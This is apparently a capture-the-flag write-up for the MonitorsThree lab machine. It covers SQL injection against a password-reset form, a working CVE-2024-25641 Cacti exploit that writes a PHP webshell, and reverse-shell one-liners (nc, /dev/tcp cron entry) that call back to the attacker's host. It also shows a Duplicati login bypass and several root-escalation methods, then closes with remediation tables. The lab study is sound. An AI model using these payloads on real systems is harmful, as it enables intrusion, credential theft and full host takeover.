<img src="Images/MonitorsThree%20-%20logo.png" width="240">

## Attack Chain

```
monitorsthree.htb
 └─► nmap → 22, 80 ; ffuf vhost → cacti.monitorsthree.htb (Cacti 1.2.26)
  └─► forgot_password.php → error-based SQLi (login form not vulnerable)
   └─► ghauri dump monitorsthree_db.users (sqlmap too slow)
    └─► hashcat -m 0 → admin:<REDACTED> → credential reuse on Cacti
     └─► CVE-2024-25641 (signature bypass, arbitrary file write) → webshell → reverse shell www-data
      └─► include/config.php → MySQL creds → dump cacti.user_auth
       └─► hashcat -m 3200 → marcus:<REDACTED>
        └─► su marcus → id_rsa → marcus shell (user.txt)
         └─► netstat → Duplicati 127.0.0.1:8200 → ssh -L forward
          └─► Duplicati-server.sqlite → login bypass (server-passphrase)
           └─► root service + host FS mounted under /source
            └─► run-script-before / SSH key restore / cron restore → root
```

## Table of Contents

- [Recon](#recon)
    - [Nmap](#nmap)
    - [Web](#web)
- [SQL Injection](#sql-injection)
- [Foothold](#foothold)
- [Lateral Movement](#lateral-movement)
- [Privilege Escalation](#privilege-escalation)
    - [Method 1 - reverse shell in the container](#method-1---reverse-shell-in-the-container)
    - [Method 2 - SSH](#method-2---ssh)
    - [Method 3 - cron job](#method-3---cron-job)
- [Findings](#findings)
- [Remediation](#remediation)
- [Cleanup](#cleanup)

---

# Recon

## Nmap

```
nmap -sVC 10.129.*.* -oA scans/monitors

PORT     STATE    SERVICE VERSION
22/tcp   open     ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.10 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 86f87d6f4291bb897291af72f301ff5b (ECDSA)
|_  256 50f9ed8e73649eaaf6089514f0a60d57 (ED25519)
80/tcp   open     http    nginx 1.18.0 (Ubuntu)
|_http-title: Did not follow redirect to http://monitorsthree.htb/
|_http-server-header: nginx/1.18.0 (Ubuntu)
8084/tcp filtered websnp
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Two ports were open, SSH and HTTP (redirect), plus one filtered on 8084.

```
echo '10.129.*.* monitorsthree.htb' | tee -a /etc/hosts
```

## Web

Company website:

![MonitorsThree - web default](Images/MonitorsThree%20-%20web%20default.png)

A login page was present but we had no credentials.

![MonitorsThree - login form](Images/MonitorsThree%20-%20login%20form.png)

The page name showed PHP was in use. There was also a forgotten-password option, but we didn't know any other user.

![MonitorsThree - reset form](Images/MonitorsThree%20-%20reset%20form.png)

### Directory listing

```
ffuf -c -w `fzf-wordlists` -u "http://monitorsthree.htb/FUZZ" -e .txt

admin                   [Status: 301, Size: 178, Words: 6, Lines: 8, Duration: 39ms]
images                  [Status: 301, Size: 178, Words: 6, Lines: 8, Duration: 40ms]
js                      [Status: 301, Size: 178, Words: 6, Lines: 8, Duration: 46ms]
css                     [Status: 301, Size: 178, Words: 6, Lines: 8, Duration: 46ms]
fonts                   [Status: 301, Size: 178, Words: 6, Lines: 8, Duration: 27ms]
```

We found the `admin` endpoint but it returned a 403 Forbidden.

### VHOST

We found a vhost named `cacti`.

```
ffuf -c -w `fzf-wordlists` -H 'Host: FUZZ.monitorsthree.htb' -u "http://monitorsthree.htb/" -fs 13560

cacti                   [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 31ms]
```

```
echo '10.129.*.* cacti.monitorsthree.htb' | tee -a /etc/hosts
```

![MonitorsThree - cacti login form](Images/MonitorsThree%20-%20cacti%20login%20form.png)

We discovered the Cacti application in version **1.2.26**. There was a login form but no credentials.

This version was vulnerable to **CVE-2024-25641**. It is an arbitrary file write in Cacti's package import feature (`package_import.php`, the `import_package()` function in `lib/import.php`), affecting versions up to and including 1.2.26. A Cacti package is a signed (gzipped) XML meant to guarantee its authenticity. The design flaw is that signature verification uses the public key contained in the package itself, so the check proves nothing. An attacker generates their own key pair, signs a malicious package with their private key, and embeds the matching public key in the package. Cacti validates the signature with that key, accepts the package, and writes the supplied files to disk. By placing a PHP file in a web-served directory (`resource/`), an attacker obtains RCE. The feature requires an authenticated account, so this is an authenticated RCE: credentials are needed first. Fixed in 1.2.27.

# SQL Injection

The login form was not vulnerable. The password reset form, however, returned an error when we injected a `'`:

![MonitorsThree - SQLi discovery](Images/MonitorsThree%20-%20SQLi%20discovery.png)

The SQL error that surfaced indicated an error-based injection. We confirmed the number of columns with a UNION:

```
'UNION SELECT 1,2,3,4,5,6,7,8,9 -- -
```

![MonitorsThree - SQLi number of columns](Images/MonitorsThree%20-%20SQLi%20number%20of%20columns.png)

The query went through with 9 columns, but the result was not reflected in the page. So we automated the dump with a tool. We grabbed the request in Burp, copied it to a file, and ran the attack. Since `sqlmap` was rather slow on this target (blind injection, one request per character), we switched to [ghauri](https://github.com/r0oth3x49/ghauri), which is much faster on blind injections because it sends far fewer detection and validation requests.

We started by enumerating the databases:

```
ghauri -r request.txt --batch --dbs

[*] monitorsthree_db
[*] information_schema
```

Then the tables of `monitorsthree_db`, the most interesting one:

```
ghauri -r request.txt --batch -D monitorsthree_db --tables

<SNIP>

Database: monitorsthree_db
[6 tables]
+---------------+
| invoice_tasks |
| invoices      |
| changelog     |
| users         |
| tasks         |
| customers     |
+---------------+
```

We noticed the `users` table and dumped it:

```
ghauri -r request.txt --batch -D monitorsthree_db -T users --dump

<SNIP>

Database: monitorsthree_db
Table: users
[4 entries]
+----+-----------+-----------------------------+----------------------------------+-------------------+-----------------------+------------+------------+-----------+
| id | username  | email                       | password                         | name              | position              | dob        | start_date | salary    |
+----+-----------+-----------------------------+----------------------------------+-------------------+-----------------------+------------+------------+-----------+
| 2  | admin     | admin@monitorsthree.htb     | <REDACTED> | Marcus Higgins    | Super User            | 1978-04-25 | 2021-01-12 | 320800.00 |
| 7  | dthompson | mwatson@monitorsthree.htb   | <REDACTED> | Michael Watson    | Website Administrator | 1985-02-15 | 2021-05-10 | 75000.00  |
| 6  | janderson | janderson@monitorsthree.htb | <REDACTED> | Jennifer Anderson | Network Engineer      | 1990-07-30 | 2021-06-20 | 68000.00  |
| 5  | mwatson   | dthompson@monitorsthree.htb | <REDACTED> | David Thompson    | Database Manager      | 1982-11-23 | 2022-09-15 | 83000.00  |
+----+-----------+-----------------------------+----------------------------------+-------------------+-----------------------+------------+------------+-----------+
```

We got a list of users with hashes that looked like unsalted MD5. We put them in a file and cracked them:

```
hashcat -m 0 hashes.txt /opt/wordlists/rockyou.txt

<SNIP>

<REDACTED>:<REDACTED>

<SNIP>
```

We cracked the `admin` password. Logging in with those creds on the main site gave nothing useful, so we tested password reuse on `cacti`, seen earlier.

# Foothold

![MonitorsThree - cacti login success](Images/MonitorsThree%20-%20cacti%20login%20success.png)

Password reuse worked. We could now exploit the CVE spotted earlier.

Searching around, we found the GitHub [advisory](https://github.com/Cacti/cacti/security/advisories/GHSA-7cmj-g5qc-pj88), which contained a PoC:

```php
<?php

$xmldata = "<xml>
   <files>
       <file>
           <name>resource/test.php</name>
           <data>%s</data>
           <filesignature>%s</filesignature>
       </file>
   </files>
   <publickey>%s</publickey>
   <signature></signature>
</xml>";
$filedata = "<?php phpinfo(); ?>";
$keypair = openssl_pkey_new();
$public_key = openssl_pkey_get_details($keypair)["key"];
openssl_sign($filedata, $filesignature, $keypair, OPENSSL_ALGO_SHA256);
$data = sprintf($xmldata, base64_encode($filedata), base64_encode($filesignature), base64_encode($public_key));
openssl_sign($data, $signature, $keypair, OPENSSL_ALGO_SHA256);
file_put_contents("test.xml", str_replace("<signature></signature>", "<signature>".base64_encode($signature)."</signature>", $data));
system("cat test.xml | gzip -9 > test.xml.gz; rm test.xml");

?>
```

The mechanism described above is clearly visible here: the script generates its own key pair (`openssl_pkey_new`), signs the file data and then the whole package with the private key, and embeds the matching public key in the XML. That is what makes the check pass on Cacti's side.

We replaced the line `$filedata = "<?php phpinfo(); ?>";` with our payload. Careful here: `$filedata` must be in single quotes, otherwise PHP interprets `$_REQUEST` as a variable to interpolate (parse error, and a corrupted payload):

```php
<?php

$xmldata = "<xml>
   <files>
       <file>
           <name>resource/hacked.php</name>
           <data>%s</data>
           <filesignature>%s</filesignature>
       </file>
   </files>
   <publickey>%s</publickey>
   <signature></signature>
</xml>";
$filedata = '<?php system($_REQUEST["cmd"]) ?>';
$keypair = openssl_pkey_new();
$public_key = openssl_pkey_get_details($keypair)["key"];
openssl_sign($filedata, $filesignature, $keypair, OPENSSL_ALGO_SHA256);
$data = sprintf($xmldata, base64_encode($filedata), base64_encode($filesignature), base64_encode($public_key));
openssl_sign($data, $signature, $keypair, OPENSSL_ALGO_SHA256);
file_put_contents("hacked.xml", str_replace("<signature></signature>", "<signature>".base64_encode($signature)."</signature>", $data));
system("cat hacked.xml | gzip -9 > hacked.xml.gz; rm hacked.xml");

?>
```

We ran the script:

```
php shell.php
```

And we uploaded our `hacked.xml.gz` file through the package import.

![MonitorsThree - import package](Images/MonitorsThree%20-%20import%20package.png)

We browsed to the webshell location and confirmed it worked.

![MonitorsThree - webshell](Images/MonitorsThree%20-%20webshell.png)

The classic `bash -i` reverse shell did not work, so we used `busybox`:

```
busybox nc 10.10.*.* 6767 -e bash
```

```
penelope -p 6767

www-data@monitorsthree:~/html/cacti/resource$
```

# Lateral Movement

We recovered MySQL creds in `include/config.php`:

```
www-data@monitorsthree:~/html/cacti/resource$ cat ../include/config.php

<SNIP>

$database_type     = 'mysql';
$database_default  = 'cacti';
$database_hostname = 'localhost';
$database_username = 'cactiuser';
$database_password = '<REDACTED>';
$database_port     = '3306';

<SNIP>
```

We connected:

```
www-data@monitorsthree:~/html/cacti/resource$ mysql -u cactiuser -p<REDACTED>

MariaDB [(none)]>
```

```
MariaDB [(none)]> show databases;
+--------------------+
| Database           |
+--------------------+
| cacti              |
| information_schema |
| mysql              |
+--------------------+
```

We recovered the user hashes:

```
MariaDB [(none)]> use cacti
MariaDB [cacti]> select username,password from user_auth;
+----------+--------------------------------------------------------------+
| username | password                                                     |
+----------+--------------------------------------------------------------+
| admin    | <REDACTED> |
| guest    | <REDACTED> |
| marcus   | <REDACTED> |
+----------+--------------------------------------------------------------+
```

We knew `marcus` existed on the target:

```
www-data@monitorsthree:~/html/cacti/resource$ ls /home
marcus
```

We put the hashes in a file and cracked them (bcrypt, mode 3200):

```
hashcat -m 3200 hashes.txt /opt/wordlists/rockyou.txt

<SNIP>

<REDACTED>:<REDACTED>

<SNIP>
```

We had marcus's password. SSH password authentication was disabled, so we switched to marcus from our `www-data` shell:

```
www-data@monitorsthree:~/html/cacti/resource$ su marcus
Password:
marcus@monitorsthree:/var/www/html/cacti/resource$
```

We grabbed the `user.txt` flag and marcus's SSH private key for a stable shell:

```
chmod 600 marcus_rsa
ssh -i marcus_rsa marcus@monitorsthree.htb
marcus@monitorsthree:~$
```

# Privilege Escalation

No sudo permissions:

```
marcus@monitorsthree:~$ sudo -l
Sorry, user marcus may not run sudo on monitorsthree.
```

We looked for listening ports and noticed `8200`, listening on localhost only:

```
marcus@monitorsthree:~$ netstat -tnlp
Active Internet connections (only servers)
Proto Recv-Q Send-Q Local Address           Foreign Address         State
tcp        0      0 127.0.0.1:44333         0.0.0.0:*               LISTEN
tcp        0      0 127.0.0.1:3306          0.0.0.0:*               LISTEN
tcp        0      0 127.0.0.53:53           0.0.0.0:*               LISTEN
tcp        0      0 0.0.0.0:8084            0.0.0.0:*               LISTEN
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN
tcp        0      0 0.0.0.0:80              0.0.0.0:*               LISTEN
tcp        0      0 127.0.0.1:8200          0.0.0.0:*               LISTEN
```

We discovered the **Duplicati** software:

```
marcus@monitorsthree:~$ curl -i 127.0.0.1:8200 -L

<SNIP>

  <title>Duplicati Login</title>

<SNIP>
```

We forwarded the port to our machine to access it:

```
ssh -i marcus_rsa -L 8200:127.0.0.1:8200 marcus@monitorsthree.htb
```

![MonitorsThree - duplicati login form](Images/MonitorsThree%20-%20duplicati%20login%20form.png)

We didn't have the password, and credential reuse failed. After some research, we found [this bypass](https://github.com/duplicati/duplicati/issues/5197) that applies when login is done with a password.

The principle: on login, the server returns a `Nonce` and a `Salt`, and the client computes `noncedpwd = base64(SHA256(nonce + saltedpwd))`, where `saltedpwd` derives from the password and the salt. That `saltedpwd` corresponds to the `server-passphrase` stored on the server side. By retrieving it directly, we bypassed the password and reproduced the computation ourselves.

We started by recovering the `server-passphrase`:

```
marcus@monitorsthree:~$ strings /opt/duplicati/config/Duplicati-server.sqlite | grep -i server-passphrase
server-passphrase-trayicon-hash<REDACTED>D@
server-passphrase-trayiconac839a84-0a97-471f-8644-a5d4aa4f2137H?
server-passphrase-saltxTfykWV1dATpFZvPhClEJLJzYA5A4L74hX7FK8XmY0I=C>
server-passphrase<REDACTED>
```

```
<REDACTED>
```

To capture with Burp, we had to add a `duplicati` entry alongside `127.0.0.1` in `/etc/hosts`. We then captured the request and intercepted its response.

![MonitorsThree - capture response](Images/MonitorsThree%20-%20capture%20response.png)

We clicked forward to capture the response, and kept the `Nonce` and `Salt` values (the nonce changes on every request):

```
{
  "Status": "OK",
  "Nonce": "p484++1NSObuXkMZhOkwgEy3xjpV1CFcl1B3y/Y4DGc=",
  "Salt": "xTfykWV1dATpFZvPhClEJLJzYA5A4L74hX7FK8XmY0I="
}
```

We checked that the salt matched the one in the config file. We used CyberChef for the conversion:

![MonitorsThree - conversion cyberchef](Images/MonitorsThree%20-%20conversion%20cyberchef.png)

Then we opened the browser console and ran:

```javascript
var saltedpwd = '<REDACTED>';
var noncedpwd = CryptoJS.SHA256(CryptoJS.enc.Hex.parse(CryptoJS.enc.Base64.parse('p484++1NSObuXkMZhOkwgEy3xjpV1CFcl1B3y/Y4DGc=') + saltedpwd)).toString(CryptoJS.enc.Base64);
console.log(noncedpwd);
```

We got the result:

```
<REDACTED>
```

We forwarded the response, replaced the password in the next request with the `noncedpwd`, URL-encoded it, and forwarded again. We were logged in.

![MonitorsThree - duplicati login success](Images/MonitorsThree%20-%20duplicati%20login%20success.png)

Key point for what follows: Duplicati was running inside a container, as root (`PUID=0` / `PGID=0` in the `docker-compose.yml`), and the host filesystem was mounted inside it under `source/`. This was the real root cause: a privileged service whose backups and restores run as root, with the host FS readable and writable. The three methods below exploit this same primitive from different angles.

## Method 1 - reverse shell in the container

Now that we could create backups, we created a malicious script containing our reverse shell at `/home/marcus/evil.sh`

```bash
#!/bin/bash

rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|bash -i 2>&1|nc 10.10.*.* 6767 >/tmp/f
```

We created a new backup and disabled encryption:

![MonitorsThree - create new backup](Images/MonitorsThree%20-%20create%20new%20backup.png)

We selected a throwaway destination:

![MonitorsThree - backup source](Images/MonitorsThree%20-%20backup%20source.png)

We then chose the backup source:

![MonitorsThree - source data](Images/MonitorsThree%20-%20source%20data.png)

At the last step, in the advanced options, we picked `run-script-before`, pointing to our script via the mounted path (`source/...`):

![MonitorsThree - run script](Images/MonitorsThree%20-%20run%20script.png)

And we ran the backup:

![MonitorsThree - run backup](Images/MonitorsThree%20-%20run%20backup.png)

```
penelope -p 6767

root@c6f014fbbd51:/app/duplicati# id
uid=0(root) gid=0(root) groups=0(root),100(users)
```

We were root, but inside the container. A root reverse shell alone is not enough to own the machine: the volume mount is what makes the difference. Since the host `/` was mounted under `source`, we could read the root flag or build stable root access on the host. We created a SUID bash by copying the host's bash through `/source`:

```
root@c6f014fbbd51:/app/duplicati# cp /source/bin/bash /source/tmp/evil && chmod 4755 /source/tmp/evil
```

The binary was owned by root on the host, with the SUID bit set. From the normal marcus shell:

```
marcus@monitorsthree:~$ ls /tmp
evil
marcus@monitorsthree:~$ /tmp/evil -p
evil-5.1# id
uid=1000(marcus) gid=1000(marcus) euid=0(root) groups=1000(marcus)
```

## Method 2 - SSH

Another method: dropping our public SSH key into `/root/.ssh` and connecting as root over SSH.

We first generated a key pair on the attacking machine (`ssh-keygen -t rsa -f root_rsa`) and placed the contents of `root_rsa.pub` into an `authorized_keys` file on the target, readable through the mount. We set this file as the backup source:

```
/source/home/marcus/authorized_keys
```

Once the backup was created (no script needed here), we went to the Restore tab and selected the file:

![MonitorsThree - restore file](Images/MonitorsThree%20-%20restore%20file.png)

Then we chose a custom location as the restore destination, pointing to root's `.ssh` on the host (`/source/root/.ssh/`):

![MonitorsThree - restore in root](Images/MonitorsThree%20-%20restore%20in%20root.png)

We confirmed, then connected as root over SSH:

```
ssh -i root_rsa root@monitorsthree.htb

root@monitorsthree:~#
```

Note: if SSH rejects the key, check the permissions (`/root/.ssh` as 700, `authorized_keys` as 600), which a Duplicati restore may set incorrectly.

## Method 3 - cron job

Same logic as Method 2, but we created a cron file that sends us a reverse shell:

```
* * * * * root /bin/bash -c "/bin/bash -i >& /dev/tcp/10.10.*.*/6767 0>&1"
```

We clicked restore and dropped our file into `/source/etc/cron.d`. After a minute, we received a root reverse shell.

> [!TIP]
> **Machine Rooted**

# Findings

| Finding                                                                             | Severity | Impact                                                                    | Remediation                                                                 |
| ----------------------------------------------------------------------------------- | -------- | ------------------------------------------------------------------------- | --------------------------------------------------------------------------- |
| SQL injection on `forgot_password.php` (`username` parameter)                       | Critical | Unauthenticated dump of the application database (users, hashes, HR data) | Prepared / parameterized queries, strict input validation                   |
| Cacti 1.2.26 - CVE-2024-25641 (arbitrary file write via package import)             | High     | Authenticated RCE as `www-data`                                           | Update Cacti to 1.2.27 or later                                             |
| Password reuse (admin application account → Cacti)                                  | High     | Lateral movement to the Cacti instance                                    | Unique credentials per service, anti-reuse policy                           |
| Duplicati running as root with the host FS mounted in the container                 | Medium   | Container root → host root (full read/write of the FS)                    | Least privilege: do not run the service as root, do not mount the host `/`  |
| Duplicati - authentication bypass via extractable `server-passphrase` (issue #5197) | Medium   | Takeover of the Duplicati interface → root execution                      | Restrict local access, protect the config database, apply Duplicati patches |
| Unsalted MD5 hashes in the application `users` table                                | Medium   | Immediate offline password cracking                                       | Slow, salted hashing algorithm (bcrypt, argon2)                             |
| Cleartext database credentials in `include/config.php`                              | Medium   | Eases lateral movement after foothold                                     | Secrets management, restrict read permissions on the file                   |

# Remediation

|Area|Recommendation|
|---|---|
|SQL injection|Rewrite database access with parameterized queries, apply least privilege on the application MySQL account, and suppress SQL error messages on the server side|
|Cacti|Apply the 1.2.27+ update, restrict access to the `cacti` vhost (network ACL), and monitor package-import usage|
|Password storage|Migrate the application's MD5 hashes to bcrypt/argon2 with a unique salt, force rotation of compromised passwords|
|Credential hygiene|Forbid reuse across services, remove cleartext credentials from config files in favor of a secrets vault|
|Duplicati|Do not run the container as root, limit the mounted volume to the strict minimum (never `/`), protect interface access, and apply upstream patches|

# Cleanup

| Location                         | Artifact                                          | Action               |
| -------------------------------- | ------------------------------------------------- | -------------------- |
| `cacti/resource/hacked.php`      | PHP webshell dropped via package import           | Delete               |
| `/source/tmp/evil` (`/tmp/evil`) | SUID root bash                                    | Delete               |
| `/root/.ssh/authorized_keys`     | Added SSH public key (Method 2)                   | Remove the added key |
| `/etc/cron.d/`                   | Reverse-shell cron file (Method 3)                | Delete               |
| Duplicati interface              | Backup job created for exploitation               | Delete the job       |
| `/home/marcus/`                  | Temporary files dropped (script, authorized_keys) | Delete               |

<div align="center">
  <img src="Images/MonitorsThree%20-%20pwned.png" width="600" alt="MonitorsThree has been Pwned">
</div>
